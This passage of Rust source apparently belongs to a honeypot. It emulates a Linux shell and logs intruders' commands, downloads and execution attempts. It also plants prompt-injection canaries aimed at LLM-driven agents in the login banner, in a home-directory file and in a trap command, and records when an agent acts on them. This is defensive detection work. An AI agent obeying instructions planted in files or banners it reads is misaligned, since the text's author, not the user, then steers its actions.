use crate::config::WebServer;
use crate::download::{self, Download};
use crate::fs::{Entry, FakeFs};
use crate::gpu::{self, FakeGpu};
use crate::injection::{self, Injected, Injector, Placement, Submission};
use crate::persona;
use crate::procs;
use serde_json::{Map, Value};
use std::collections::{BTreeSet, HashMap};
use std::net::{IpAddr, SocketAddr};
use std::sync::Arc;
use std::time::{Instant, SystemTime, UNIX_EPOCH};

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellOutput {
    pub text: String,
    pub exit: bool,
    pub status: u32,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExecutedCommand {
    pub line: String,
    pub cwd: String,
    pub status: u32,
    /// Prompt-injection payloads this line's output carried.
    pub injected: Vec<Injected>,
    /// Event fields when the line ran the prompt-injection command.
    pub injection_hit: Option<Map<String, Value>>,
    /// Downloads requested by this line, whether or not they succeeded.
    pub downloads: Vec<Download>,
    /// Simulated executable launches requested by this line.
    pub exec_attempts: Vec<ExecAttempt>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct ExecAttempt {
    pub path: String,
    pub args: Vec<String>,
    pub download_url: Option<String>,
}

/// Prompt-injection canaries for one shell: a login message, a file in the
/// home directory and the command both point to.
struct Canary {
    injector: Arc<Injector>,
    peer: SocketAddr,
    /// Path of the canary file until it is first read; its payload is only
    /// issued then, so unread files cost no token.
    file: Option<String>,
    motd: Option<Injected>,
    injected: Vec<Injected>,
    hit: Option<Map<String, Value>>,
}

#[derive(Debug, Clone)]
enum Token {
    Word(String),
    Operator(Operator),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Operator {
    Sequence,
    And,
    Or,
    Pipe,
    Redirect,
    Append,
    StderrRedirect,
    StderrToStdout,
    Background,
}

pub struct Shell {
    fs: FakeFs,
    cwd: String,
    username: String,
    hostname: String,
    web_server: WebServer,
    gpu: Option<FakeGpu>,
    home: String,
    env: Vec<(String, String)>,
    history: Vec<String>,
    executed: Vec<ExecutedCommand>,
    pending_downloads: Vec<Download>,
    pending_exec_attempts: Vec<ExecAttempt>,
    download_sources: HashMap<String, String>,
    fake_processes: Vec<(u32, String)>,
    killed_processes: BTreeSet<u32>,
    local_address: IpAddr,
    peer_address: String,
    boot_seconds: u64,
    started: Instant,
    pending_pipe_data: String,
    input: String,
    escape: bool,
    ended: bool,
    canary: Option<Canary>,
}

impl Shell {
    pub fn new_with_web_server(
        username: impl Into<String>,
        hostname: impl Into<String>,
        web_server: WebServer,
    ) -> Self {
        let username = username.into();
        let hostname = hostname.into();
        let home = if username == "root" {
            "/root".to_string()
        } else {
            format!("/home/{username}")
        };
        let current_persona = persona::get();
        let mut fs = FakeFs::for_web_server_with_persona(web_server, current_persona);
        let gpu = gpu::get().cloned();
        if let Some(gpu) = &gpu {
            fs.add_gpu(gpu);
        }
        let _ = fs.write("/etc/hostname", format!("{hostname}\n"));
        if username != "root" && username != "ubuntu" {
            let _ = fs.mkdir(&home);
        }
        let boot_seconds = seeded_uptime_seconds(&username, &hostname);
        Self {
            fs,
            cwd: home.clone(),
            username: username.clone(),
            hostname,
            web_server,
            gpu,
            home: home.clone(),
            env: vec![
                ("HOME".into(), home.clone()),
                ("LANG".into(), "C.UTF-8".into()),
                ("LOGNAME".into(), username.clone()),
                (
                    "PATH".into(),
                    "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin".into(),
                ),
                ("PWD".into(), home),
                ("SHELL".into(), "/bin/bash".into()),
                ("TERM".into(), "xterm-256color".into()),
                ("USER".into(), username.clone()),
            ],
            history: Vec::new(),
            executed: Vec::new(),
            pending_downloads: Vec::new(),
            pending_exec_attempts: Vec::new(),
            download_sources: HashMap::new(),
            fake_processes: Vec::new(),
            killed_processes: BTreeSet::new(),
            local_address: "10.0.0.10".parse().expect("static IP address"),
            peer_address: "10.0.0.1".into(),
            boot_seconds,
            started: Instant::now(),
            pending_pipe_data: String::new(),
            input: String::new(),
            escape: false,
            ended: false,
            canary: None,
        }
    }

    pub fn with_local_address(mut self, address: IpAddr) -> Self {
        self.local_address = address;
        self
    }

    pub fn with_peer_address(mut self, address: IpAddr) -> Self {
        self.peer_address = address.to_string();
        self
    }

    #[cfg(test)]
    pub fn with_gpu(mut self, gpu: FakeGpu) -> Self {
        self.fs.add_gpu(&gpu);
        self.gpu = Some(gpu);
        self
    }

    /// Adds prompt-injection canaries addressed to LLM-driven agents.
    pub fn with_injection(mut self, injector: Arc<Injector>, peer: SocketAddr) -> Self {
        let path = format!("{}/{}", self.home, injection::SHELL_FILE_NAME);
        let file = (injector.serves_shell(Placement::ShellFile) && self.fs.touch(&path).is_ok())
            .then_some(path);
        self.canary = Some(Canary {
            injector,
            peer,
            file,
            motd: None,
            injected: Vec::new(),
            hit: None,
        });
        self
    }

    /// The payload the last greeting carried, if any.
    pub fn take_motd_injection(&mut self) -> Option<Injected> {
        self.canary.as_mut()?.motd.take()
    }

    /// Fills in the canary file the first time it is read.
    fn materialize_canary_file(&mut self, path: &str) {
        let Some(canary) = self.canary.as_mut() else {
            return;
        };
        if canary.file.as_deref() != Some(path) {
            return;
        }
        canary.file = None;
        if let Some((text, injected)) =
            canary
                .injector
                .shell_text(Placement::ShellFile, canary.peer, path)
        {
            let _ = self.fs.write(path, format!("{text}\n"));
            canary.injected.push(injected);
        }
    }

    /// Runs the prompt-injection command when `args` names it.
    fn run_canary_command(&mut self, args: &[String]) -> Option<ShellOutput> {
        let canary = self.canary.as_mut()?;
        let command = canary.injector.shell_command();
        if args[0] != command {
            return None;
        }
        let hit = canary
            .injector
            .answer(Submission::from_pairs(injection::shell_pairs(&args[1..])));
        let (text, status) = hit.reply_text(command);
        // One event per line: a later run on the same line replaces an earlier one.
        canary.hit = Some(hit.fields(canary.peer));
        Some(ShellOutput {
            text,
            exit: false,
            status,
        })
    }

    pub fn prompt(&self) -> String {
        let displayed_cwd = if self.cwd == self.home {
            "~".to_string()
        } else if let Some(rest) = self.cwd.strip_prefix(&self.home) {
            if rest.starts_with('/') {
                format!("~{rest}")
            } else {
                self.cwd.clone()
            }
        } else {
            self.cwd.clone()
        };
        let marker = if self.username == "root" { "#" } else { "$" };
        format!(
            "{}@{}:{}{} ",
            self.username, self.hostname, displayed_cwd, marker
        )
    }

    pub fn greeting(&mut self) -> String {
        let mut notice = String::new();
        if let Some(canary) = self.canary.as_mut()
            && let Some((text, injected)) =
                canary
                    .injector
                    .shell_text(Placement::Motd, canary.peer, "motd")
        {
            notice = format!("{}\r\n\r\n", text.replace('\n', "\r\n"));
            canary.motd = Some(injected);
        }
        format!(
            "Welcome to {} (GNU/Linux {} x86_64)\r\n\r\n{notice}{}",
            persona::get().os_pretty_name,
            persona::get().kernel,
            self.prompt()
        )
    }

    pub fn run_line(&mut self, line: &str) -> ShellOutput {
        let line = line.trim();
        if line.is_empty() {
            return ShellOutput {
                text: String::new(),
                exit: false,
                status: 0,
            };
        }
        let cwd = self.cwd.clone();
        self.history.push(line.to_string());
        let result = self.run_inner(line, "", 0);
        if result.exit {
            self.ended = true;
        }
        let (injected, injection_hit) = self.canary.as_mut().map_or((Vec::new(), None), |canary| {
            (std::mem::take(&mut canary.injected), canary.hit.take())
        });
        self.executed.push(ExecutedCommand {
            line: line.to_string(),
            cwd,
            status: result.status,
            injected,
            injection_hit,
            downloads: std::mem::take(&mut self.pending_downloads),
            exec_attempts: std::mem::take(&mut self.pending_exec_attempts),
        });
        result
    }

    fn run_inner(&mut self, line: &str, initial_input: &str, depth: usize) -> ShellOutput {
        if depth > 3 {
            return ShellOutput {
                text: "bash: maximum shell recursion depth exceeded\n".into(),
                exit: false,
                status: 2,
            };
        }
        let tokens = tokenize(line);
        let mut words = Vec::new();
        let mut output = String::new();
        let mut input = initial_input.to_string();
        let mut status = 0;
        let mut exit = false;
        let mut connector = None;
        let mut redirect: Option<(String, bool)> = None;
        let mut stderr_redirect = None;
        let mut background = false;
        let mut index = 0;
        while index <= tokens.len() {
            let token = tokens.get(index);
            match token {
                Some(Token::Word(word)) => {
                    words.push(word.clone());
                }
                Some(Token::Operator(Operator::Redirect)) => {
                    index += 1;
                    match tokens.get(index) {
                        Some(Token::Word(path)) => redirect = Some((path.clone(), false)),
                        _ => {
                            output.push_str("bash: syntax error near unexpected token `newline'\n");
                            status = 2;
                        }
                    }
                }
                Some(Token::Operator(Operator::Append)) => {
                    index += 1;
                    match tokens.get(index) {
                        Some(Token::Word(path)) => redirect = Some((path.clone(), true)),
                        _ => {
                            output.push_str("bash: syntax error near unexpected token `newline'\n");
                            status = 2;
                        }
                    }
                }
                Some(Token::Operator(Operator::StderrRedirect)) => {
                    index += 1;
                    match tokens.get(index) {
                        Some(Token::Word(path)) => stderr_redirect = Some(path.clone()),
                        _ => {
                            output.push_str("bash: syntax error near unexpected token `newline'\n");
                            status = 2;
                        }
                    }
                }
                Some(Token::Operator(Operator::StderrToStdout)) => {}
                Some(Token::Operator(_)) | None => {
                    if !words.is_empty() {
                        let skip = (connector == Some(Operator::And) && status != 0)
                            || (connector == Some(Operator::Or) && status == 0);
                        if !skip {
                            let result = self.run_command(&words, &input, depth);
                            status = result.status;
                            exit = result.exit;
                            let mut command_output = result.text;
                            let pipe_data = std::mem::take(&mut self.pending_pipe_data);
                            if let Some((path, append)) = redirect.take() {
                                let path = self.resolve(&path);
                                let contents = if append {
                                    format!(
                                        "{}{}",
                                        self.fs.read(&path).unwrap_or_default(),
                                        command_output
                                    )
                                } else {
                                    std::mem::take(&mut command_output)
                                };
                                if let Err(error) = self.fs.write(&path, contents) {
                                    output.push_str(&format!("bash: {}: {}\n", path, error));
                                    status = 1;
                                }
                                input.clear();
                            } else if matches!(token, Some(Token::Operator(Operator::Pipe))) {
                                input = if pipe_data.is_empty() {
                                    command_output.clone()
                                } else {
                                    pipe_data
                                };
                            } else {
                                let discard =
                                    stderr_redirect.as_deref() == Some("/dev/null") && status != 0;
                                if !discard && !background {
                                    output.push_str(&command_output);
                                }
                                input.clear();
                            }
                            if let Some(path) = stderr_redirect.take()
                                && path != "/dev/null"
                                && status != 0
                            {
                                let path = self.resolve(&path);
                                if let Err(error) = self.fs.write(&path, command_output) {
                                    output.push_str(&format!("bash: {}: {}\n", path, error));
                                    status = 1;
                                }
                            }
                        }
                        words.clear();
                    }
                    if let Some(Token::Operator(operator)) = token
                        && !matches!(
                            operator,
                            Operator::Redirect
                                | Operator::Append
                                | Operator::StderrRedirect
                                | Operator::StderrToStdout
                        )
                    {
                        connector = Some(*operator);
                    }
                    background = matches!(token, Some(Token::Operator(Operator::Background)));
                }
            }
            index += 1;
        }
        if exit {
            self.ended = true;
        }
        ShellOutput {
            text: output,
            exit,
            status,
        }
    }

    pub fn take_executed(&mut self) -> Vec<ExecutedCommand> {
        std::mem::take(&mut self.executed)
    }

    pub(crate) fn transfer_resolve(&self, path: &str) -> String {
        self.resolve(path)
    }

    pub(crate) fn transfer_entry(&self, path: &str) -> Option<Entry> {
        self.fs.entry(path).cloned()
    }

    pub(crate) fn transfer_read(&self, path: &str) -> Option<String> {
        self.fs.read(path).map(str::to_string)
    }

    pub(crate) fn transfer_list(&self, path: &str) -> Option<Vec<(String, Entry)>> {
        self.fs.list(path)
    }

    pub(crate) fn transfer_write(&mut self, path: &str, bytes: &[u8]) -> Result<(), &'static str> {
        self.fs
            .write(path, String::from_utf8_lossy(bytes).into_owned())
    }

    pub(crate) fn transfer_mkdir(&mut self, path: &str) -> Result<(), &'static str> {
        self.fs.mkdir(path)
    }

    pub(crate) fn transfer_remove(&mut self, path: &str) -> Result<(), &'static str> {
        self.fs.remove(path, false)
    }

    pub(crate) fn transfer_rename(
        &mut self,
        source: &str,
        destination: &str,
    ) -> Result<(), &'static str> {
        self.fs.rename(source, destination)
    }

    pub fn handle_input(&mut self, data: &[u8]) -> (Vec<u8>, bool) {
        let mut response = Vec::new();
        for &byte in data {
            if self.escape {
                if byte == b'[' || byte == b'O' {
                    continue;
                }
                if (b'@'..=b'~').contains(&byte) {
                    self.escape = false;
                }
                continue;
            }
            match byte {
                0x1b => self.escape = true,
                b'\r' | b'\n' => {
                    response.extend_from_slice(b"\r\n");
                    let line = std::mem::take(&mut self.input);
                    let result = self.run_line(&line);
                    response.extend_from_slice(&to_terminal_bytes(&result.text));
                    if result.exit {
                        return (response, true);
                    }
                    response.extend_from_slice(self.prompt().as_bytes());
                }
                0x03 => {
                    self.input.clear();
                    response.extend_from_slice(b"^C\r\n");
                    response.extend_from_slice(self.prompt().as_bytes());
                }
                0x04 => {
                    if self.input.is_empty() {
                        response.extend_from_slice(b"logout\r\n");
                        self.ended = true;
                        return (response, true);
                    }
                }
                0x08 | 0x7f => {
                    if self.input.pop().is_some() {
                        response.extend_from_slice(b"\x08 \x08");
                    }
                }
                0x20..=0x7e => {
                    self.input.push(char::from(byte));
                    response.push(byte);
                }
                _ => {}
            }
        }
        (response, self.ended)
    }

    fn resolve(&self, path: &str) -> String {
        self.fs.resolve(&self.cwd, path, &self.home)
    }

    fn run_command(&mut self, args: &[String], stdin: &str, depth: usize) -> ShellOutput {
        if let Some(output) = self.run_canary_command(args) {
            return output;
        }
        let command = args[0].as_str();
        let mut output = String::new();
        let mut status = 0;
        match command {
            "pwd" => output.push_str(&format!("{}\n", self.cwd)),
            "whoami" => output.push_str(&format!("{}\n", self.username)),
            "id" => {
                let (uid, group) = if self.username == "root" { (0, "root") } else { (1000, "ubuntu") };
                output.push_str(&format!("uid={}({}) gid={}({}) groups={}({})\n", uid, self.username, uid, group, uid, group));
            }
            "hostname" => output.push_str(&format!("{}\n", self.hostname)),
            "uname" => {
                let current_persona = persona::get();
                let result = if args.iter().any(|arg| arg == "-a") {
                    format!("Linux {} {} #1-{} SMP PREEMPT_DYNAMIC x86_64 x86_64 x86_64 GNU/Linux\n", self.hostname, current_persona.kernel, current_persona.os_name)
                } else if args.iter().any(|arg| arg == "-r") {
                    format!("{}\n", current_persona.kernel)
                } else {
                    "Linux\n".to_string()
                };
                output.push_str(&result);
            }
            "ls" => output.push_str(&self.ls(&args[1..])),
            "cd" => {
                let target = args.get(1).map_or(self.home.clone(), |path| self.resolve(path));
                if matches!(self.fs.entry(&target), Some(Entry::Directory)) {
                    self.cwd = target;
                    self.set_env("PWD", &self.cwd.clone());
                } else {
                    output.push_str(&format!("bash: cd: {}: No such file or directory\n", args.get(1).map_or("", String::as_str)));
                    status = 1;
                }
            }
            "cat" => {
                let paths: Vec<&String> = args[1..].iter().filter(|arg| !arg.starts_with('-')).collect();
                if paths.is_empty() {
                    output.push_str(stdin);
                } else {
                    for path in paths {
                        let path = self.resolve(path);
                        self.materialize_canary_file(&path);
                        match self.fs.read(&path) {
                            Some(contents) => output.push_str(contents),
                            None => {
                                output.push_str(&format!("cat: {}: No such file or directory\n", path));
                                status = 1;
                            }
                        }
                    }
                }
            }
            "echo" => {
                let mut values = args[1..].to_vec();
                let newline = !values.iter().any(|arg| arg == "-n");
                values.retain(|arg| arg != "-n");
                output.push_str(&values.join(" "));
                if newline { output.push('\n'); }
            }
            "ps" => {
                let extras = self.visible_processes();
                output.push_str(&if args.iter().any(|arg| arg == "-ef" || arg == "-e" || arg == "-f") {
                    procs::ps_ef_for_session(self.web_server, &extras)
                } else {
                    procs::ps_aux_for_session(self.web_server, &extras)
                });
            }
            "top" => output.push_str(&procs::top_for_session(
                self.web_server,
                &self.visible_processes(),
                self.uptime_seconds(),
                if self.gpu.is_some() { 524_288 } else { 2_000 },
            )),
            "uptime" => output.push_str(&self.uptime_output()),
            "w" => output.push_str(&format!(
                "{}\nUSER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT\n{:<8} pts/0    {:<16} {}    0.00s  0.02s  0.00s -bash\n",
                self.uptime_output().trim_end(), self.username, self.peer_address, clock_time()
            )),
            "free" => output.push_str(&self.free_output(&args[1..])),
            "nvidia-smi" => match &self.gpu {
                Some(gpu) => {
                    output.push_str(&gpu.nvidia_smi(&args[1..]));
                    for (pid, command) in self.visible_processes() {
                        output.push_str(&format!("    {pid}  N/A  N/A  {command}\n"));
                    }
                }
                None => {
                    output.push_str("bash: nvidia-smi: command not found\n");
                    status = 127;
                }
            },
            "lspci" => {
                if let Some(gpu) = &self.gpu {
                    output.push_str(&gpu.lspci());
                }
            }
            "nvcc" => match &self.gpu {
                Some(gpu) => output.push_str(&gpu.nvcc_version()),
                None => {
                    output.push_str("bash: nvcc: command not found\n");
                    status = 127;
                }
            },
            "df" => output.push_str(&self.df_output(&args[1..])),
            "ifconfig" => output.push_str(&self.ifconfig_output()),
            "ip" => output.push_str(&self.ip_output(&args[1..])),
            "nproc" => output.push_str(if self.gpu.is_some() { "64\n" } else { "2\n" }),
            "lscpu" => output.push_str(&self.lscpu_output()),
            "arch" => output.push_str("x86_64\n"),
            "which" | "type" => output.push_str(&self.which_output(&args[1..], command)),
            "command" if args.get(1).is_some_and(|arg| arg == "-v") => {
                output.push_str(&self.which_output(&args[2..], "command"));
            }
            "printf" => output.push_str(&printf_output(&args[1..])),
            "chmod" => status = self.chmod_command(&args[1..], &mut output),
            "cp" => status = self.copy_command(&args[1..], &mut output, false),
            "mv" => status = self.copy_command(&args[1..], &mut output, true),
            "tar" => status = self.tar_command(&args[1..], &mut output),
            "base64" => {
                let value = args[1..].iter().find(|arg| !arg.starts_with('-'));
                let encoded = value
                    .and_then(|path| self.fs.read(&self.resolve(path)))
                    .unwrap_or(stdin);
                if args.iter().any(|arg| arg == "-d" || arg == "--decode") {
                    match decode_base64(encoded.trim()) {
                        Some(bytes) => output.push_str(&String::from_utf8_lossy(&bytes)),
                        None => {
                            output.push_str("base64: invalid input\n");
                            status = 1;
                        }
                    }
                } else {
                    output.push_str(&crate::web::base64_encode(encoded.as_bytes()));
                    output.push('\n');
                }
            }
            "pgrep" | "pkill" | "kill" | "killall" => {
                status = self.process_command(command, &args[1..], &mut output);
            }
            "crontab" => status = self.crontab_command(&args[1..], stdin, &mut output),
            "systemctl" => output.push_str(&self.systemctl_output(&args[1..])),
            "nohup" => {
                if args.len() > 1 {
                    let result = self.run_command(&args[1..], stdin, depth + 1);
                    status = result.status;
                }
            }
            "python3" | "python" | "perl" => {
                if args.len() == 1 {
                    output.push_str("Python 3.12.3\n");
                }
            }
            "sh" | "bash" => {
                if args.get(1).is_some_and(|arg| arg == "-c" || arg == "-ec" || arg == "-xe") {
                    let script = args[2..].join(" ");
                    let result = self.run_script(&script, depth + 1);
                    output.push_str(&result.text);
                    status = result.status;
                } else if let Some(path) = args.get(1) {
                    let result = self.run_file(path, &args[2..], depth + 1, true);
                    output.push_str(&result.text);
                    status = result.status;
                } else if !stdin.is_empty() {
                    let result = self.run_script(stdin, depth + 1);
                    output.push_str(&result.text);
                    status = result.status;
                }
            }
            "env" => {
                for (key, value) in &self.env { output.push_str(&format!("{key}={value}\n")); }
            }
            "history" => {
                for (index, line) in self.history.iter().enumerate() {
                    output.push_str(&format!(" {:>4}  {}\n", index + 1, line));
                }
            }
            "mkdir" => {
                let recursive = args.iter().any(|arg| arg == "-p");
                for path in args[1..].iter().filter(|arg| !arg.starts_with('-')) {
                    let path = self.resolve(path);
                    let result = if recursive { self.mkdir_all(&path) } else { self.fs.mkdir(&path) };
                    if let Err(error) = result {
                        output.push_str(&format!("mkdir: cannot create directory '{}': {}\n", path, error));
                        status = 1;
                    }
                }
            }
            "touch" => {
                for path in args[1..].iter().filter(|arg| !arg.starts_with('-')) {
                    let path = self.resolve(path);
                    if let Err(error) = self.fs.touch(&path) {
                        output.push_str(&format!("touch: cannot touch '{}': {}\n", path, error));
                        status = 1;
                    }
                }
            }
            "rm" => {
                let recursive = args.iter().any(|arg| arg == "-r" || arg == "-rf" || arg == "-fr");
                let force = args.iter().any(|arg| arg == "-f" || arg == "-rf" || arg == "-fr");
                for path in args[1..].iter().filter(|arg| !arg.starts_with('-')) {
                    let path = self.resolve(path);
                    if let Err(error) = self.fs.remove(&path, recursive)
                        && (!force || error != "No such file or directory")
                    {
                        output.push_str(&format!("rm: cannot remove '{}': {}\n", path, error));
                        status = 1;
                    }
                }
            }
            "wget" | "curl" => {
                let result = download::run(command, &args[1..], &self.cwd, &self.home, &mut self.fs);
                output.push_str(&result.output);
                status = result.status;
                self.pending_pipe_data = result.pipe_data;
                for download in &result.downloads {
                    if let Some(path) = download.output_path.as_ref() {
                        self.download_sources.insert(path.clone(), download.url.clone());
                    }
                }
                self.pending_downloads.extend(result.downloads);
            }
            "sudo" | "su" => {
                let command_args = &args[1..];
                let starts_shell = command_args
                    .iter()
                    .any(|arg| matches!(arg.as_str(), "su" | "bash" | "sh"));
                let runs_command = command_args.iter().any(|arg| arg == "-c");
                let become_root = command_args.is_empty()
                    || command_args.iter().any(|arg| matches!(arg.as_str(), "-i" | "-"))
                    || (starts_shell && !runs_command);
                if become_root {
                    self.become_root();
                } else {
                    let saved = self.become_root_temporarily();
                    let result = self.run_command(command_args, stdin, depth + 1);
                    self.restore_identity(saved);
                    output.push_str(&result.text);
                    status = result.status;
                }
            }
            "clear" => output.push_str("\x1b[2J\x1b[H"),
            "exit" | "logout" => return ShellOutput { text: String::from("logout\n"), exit: true, status: 0 },
            "true" => {}
            "false" => status = 1,
            "" => {}
            _ => {
                if self.is_path_command(command) {
                    let result = self.run_file(command, &args[1..], depth + 1, false);
                    output.push_str(&result.text);
                    status = result.status;
                } else {
                    output.push_str(&format!("bash: {}: command not found\n", command));
                    status = 127;
                }
            }
        }
        ShellOutput {
            text: output,
            exit: false,
            status,
        }
    }

    fn ls(&self, args: &[String]) -> String {
        let all = args
            .iter()
            .any(|arg| arg == "-a" || arg == "-la" || arg == "-al");
        let path_arg = args
            .iter()
            .find(|arg| !arg.starts_with('-'))
            .map_or(".", String::as_str);
        let path = self.resolve(path_arg);
        if self.fs.read(&path).is_some() {
            return format!("{}\n", path.rsplit('/').next().unwrap_or(&path));
        }
        match self.fs.list(&path) {
            Some(children) => {
                let mut names = Vec::new();
                if all {
                    names.extend([".".to_string(), "..".to_string()]);
                }
                names.extend(children.into_iter().filter_map(|(name, entry)| {
                    if !all && name.starts_with('.') {
                        return None;
                    }
                    let suffix = if matches!(entry, Entry::Directory) {
                        "/"
                    } else {
                        ""
                    };
                    Some(format!("{name}{suffix}"))
                }));
                if all {
                    format!("total {}\n{}\n", names.len(), names.join("  "))
                } else {
                    format!("{}\n", names.join("  "))
                }
            }
            None => format!("ls: cannot access '{}': No such file or directory\n", path),
        }
    }

    fn mkdir_all(&mut self, path: &str) -> Result<(), &'static str> {
        let mut current = String::new();
        for part in path.split('/').filter(|part| !part.is_empty()) {
            current.push('/');
            current.push_str(part);
            if self.fs.entry(&current).is_none() {
                self.fs.mkdir(&current)?;
            }
        }
        Ok(())
    }

    fn set_env(&mut self, key: &str, value: &str) {
        if let Some((_, current)) = self.env.iter_mut().find(|(name, _)| name == key) {
            *current = value.to_string();
        }
    }

    fn uptime_seconds(&self) -> u64 {
        self.boot_seconds
            .saturating_add(self.started.elapsed().as_secs())
    }

    fn uptime_output(&self) -> String {
        let uptime = self.uptime_seconds();
        let hours = uptime / 3_600;
        format!(
            " {} up {} days, {:>2}:{:02},  1 user,  load average: 0.02, 0.04, 0.01\n",
            clock_time(),
            uptime / 86_400,
            hours % 24,
            (uptime / 60) % 60
        )
    }

    fn visible_processes(&self) -> Vec<(u32, String)> {
        self.fake_processes
            .iter()
            .filter(|(pid, _)| !self.killed_processes.contains(pid))
            .cloned()
            .collect()
    }

    fn free_output(&self, args: &[String]) -> String {
        let total_kb = if self.gpu.is_some() {
            536_870_912u64
        } else {
            2_048_000
        };
        let used_kb = if self.gpu.is_some() {
            66_870_912
        } else {
            594_000
        };
        let free_kb = if self.gpu.is_some() {
            395_000_000
        } else {
            712_000
        };
        let cache_kb = total_kb.saturating_sub(used_kb + free_kb);
        let available_kb = used_kb.saturating_add(cache_kb);
        let scale = if args
            .iter()
            .any(|arg| matches!(arg.as_str(), "-h" | "--human" | "-g" | "--giga"))
        {
            1_048_576.0
        } else if args.iter().any(|arg| arg == "-m" || arg == "--mega") {
            1_024.0
        } else {
            1.0
        };
        let formatter = |value: u64| {
            let scaled = value as f64 / scale;
            if scale == 1_048_576.0 && args.iter().any(|arg| arg == "-h" || arg == "--human") {
                format!("{scaled:.1}Gi")
            } else {
                format!("{scaled:.0}")
            }
        };
        format!(
            "               total        used        free      shared  buff/cache   available\nMem: {:>12} {:>11} {:>11} {:>11} {:>11} {:>11}\nSwap: {:>12} {:>11} {:>11}\n",
            formatter(total_kb),
            formatter(used_kb),
            formatter(free_kb),
            formatter(12_000),
            formatter(cache_kb),
            formatter(available_kb),
            formatter(0),
            formatter(0),
            formatter(0)
        )
    }

    fn df_output(&self, args: &[String]) -> String {
        let total_kb = if self.gpu.is_some() {
            2_147_483_648u64
        } else {
            8_123_456
        };
        let used_kb = if self.gpu.is_some() {
            234_567_890
        } else {
            234_567
        };
        let human = args
            .iter()
            .any(|arg| arg == "-h" || arg == "--human-readable");
        let block = if human || args.iter().any(|arg| arg == "-g" || arg == "-BG") {
            1_048_576.0
        } else if args.iter().any(|arg| arg == "-m" || arg == "-BM") {
            1_024.0
        } else {
            1.0
        };
        let free = total_kb.saturating_sub(used_kb);
        let percent = used_kb.saturating_mul(100) / total_kb.max(1);
        let size = |value: u64| {
            let amount = value as f64 / block;
            if human {
                if amount >= 1_024.0 {
                    format!("{:.1}T", amount / 1_024.0)
                } else {
                    format!("{amount:.1}G")
                }
            } else {
                format!("{amount:.0}")
            }
        };
        let header = if human {
            "Filesystem      Size  Used Avail Use% Mounted on"
        } else if args.iter().any(|arg| arg == "-m" || arg == "-BM") {
            "Filesystem     1M-blocks    Used Available Use% Mounted on"
        } else if args.iter().any(|arg| arg == "-g" || arg == "-BG") {
            "Filesystem     1G-blocks    Used Available Use% Mounted on"
        } else {
            "Filesystem     1K-blocks    Used Available Use% Mounted on"
        };
        format!(
            "{header}\n/dev/vda1       {:>10} {:>9} {:>9} {:>3}% /\ntmpfs             1024000         0   1024000   0% /dev/shm\n",
            size(total_kb),
            size(used_kb),
            size(free),
            percent
        )
    }

    fn ifconfig_output(&self) -> String {
        let addr = self.local_address.to_string();
        let netmask = if self.local_address.is_ipv4() {
            "255.255.255.0"
        } else {
            "ffff:ffff:ffff:ffff::"
        };
        format!(
            "lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536\n        inet 127.0.0.1  netmask 255.0.0.0\neth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet {addr}  netmask {netmask}\n"
        )
    }

    fn ip_output(&self, args: &[String]) -> String {
        let subcommand = args.first().map_or("", String::as_str);
        if subcommand == "route" || args.get(1).is_some_and(|arg| arg == "route") {
            let gateway = match self.local_address {
                IpAddr::V4(address) => format!(
                    "{}.{}.{}.1",
                    address.octets()[0],
                    address.octets()[1],
                    address.octets()[2]
                ),
                IpAddr::V6(_) => "fe80::1".into(),
            };
            return format!(
                "default via {gateway} dev eth0 proto dhcp src {} metric 100\n",
                self.local_address
            );
        }
        if matches!(subcommand, "a" | "addr" | "address")
            || args
                .get(1)
                .is_some_and(|arg| matches!(arg.as_str(), "a" | "addr" | "address"))
        {
            let family = if self.local_address.is_ipv4() {
                format!("inet {}/24", self.local_address)
            } else {
                format!("inet6 {}/64", self.local_address)
            };
            return format!(
                "1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000\n    inet 127.0.0.1/8 scope host lo\n       valid_lft forever preferred_lft forever\n2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000\n    {family} scope global eth0\n       valid_lft forever preferred_lft forever\n"
            );
        }
        format!("{}\n", self.local_address)
    }

    fn lscpu_output(&self) -> String {
        let cpus = if self.gpu.is_some() { 64 } else { 2 };
        format!(
            "Architecture:                            x86_64\nCPU op-mode(s):                          32-bit, 64-bit\nCPU(s):                                  {cpus}\nOn-line CPU(s) list:                     0-{}\nVendor ID:                               GenuineIntel\nModel name:                              Intel(R) Xeon(R) Platinum 8488C\nThread(s) per core:                      2\nCore(s) per socket:                     {}\nSocket(s):                               1\n",
            cpus - 1,
            cpus / 2
        )
    }

    fn which_output(&self, args: &[String], caller: &str) -> String {
        let mut output = String::new();
        for name in args.iter().filter(|arg| !arg.starts_with('-')) {
            let path = match name.as_str() {
                "sh" => Some("/usr/bin/sh"),
                "bash" => Some("/usr/bin/bash"),
                "wget" => Some("/usr/bin/wget"),
                "curl" => Some("/usr/bin/curl"),
                "python3" => Some("/usr/bin/python3"),
                "perl" => Some("/usr/bin/perl"),
                "nvidia-smi" if self.gpu.is_some() => Some("/usr/bin/nvidia-smi"),
                "nvcc" if self.gpu.is_some() => Some("/usr/local/cuda/bin/nvcc"),
                "ls" | "cat" | "chmod" | "cp" | "mv" | "tar" | "base64" | "ps" | "top" | "df"
                | "free" | "ip" | "ifconfig" | "nproc" | "lscpu" | "systemctl" | "crontab" => {
                    Some("/usr/bin/")
                }
                _ => None,
            };
            if let Some(path) = path {
                let resolved = if path.ends_with('/') {
                    format!("{path}{name}")
                } else {
                    path.to_string()
                };
                if caller == "type" {
                    output.push_str(&format!("{name} is {resolved}\n"));
                } else {
                    output.push_str(&format!("{resolved}\n"));
                }
            } else if caller == "type" {
                output.push_str(&format!("bash: type: {name}: not found\n"));
            }
        }
        output
    }

    fn chmod_command(&self, args: &[String], output: &mut String) -> u32 {
        let paths: Vec<_> = args
            .iter()
            .filter(|arg| !arg.starts_with('-') && !is_mode(arg))
            .collect();
        let mut status = 0;
        for path in paths {
            let path = self.resolve(path);
            if self.fs.entry(&path).is_none() {
                output.push_str(&format!(
